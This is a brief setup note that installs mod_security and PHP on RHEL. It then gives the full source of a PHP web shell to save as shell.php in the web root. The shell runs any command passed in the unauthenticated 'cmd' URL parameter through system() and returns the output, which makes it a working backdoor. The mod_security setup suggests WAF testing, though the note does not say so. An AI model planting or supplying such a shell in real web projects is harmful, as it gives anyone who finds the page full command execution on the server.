# Mod_security and PHP Install (RHEL)
Run the following command:
```
sudo dnf install mod_security mod_security_crs php php-common php-opcache php-cli php-gd php-curl php-mysqlnd -y
```

Start the services with:
```
sudo systemctl enable php-fpm
sudo systemctl start php-fpm
sudo systemctl status php-fpm
```

# Web Shell
To create a webshell on your web server add the following to `/var/www/html/shell.php`:
```
<html>
<body>
<form method="GET" name="<?php echo basename($_SERVER['PHP_SELF']); ?>">
<input type="TEXT" name="cmd" autofocus id="cmd" size="80">
<input type="SUBMIT" value="Execute">
</form>
<pre>
<?php
    if(isset($_GET['cmd']))
    {
        system($_GET['cmd'] . ' 2>&1');
    }
?>
</pre>
</body>
</html>
```
Credit to [joswr1ght](https://gist.github.com/joswr1ght/22f40787de19d80d110b37fb79ac3985)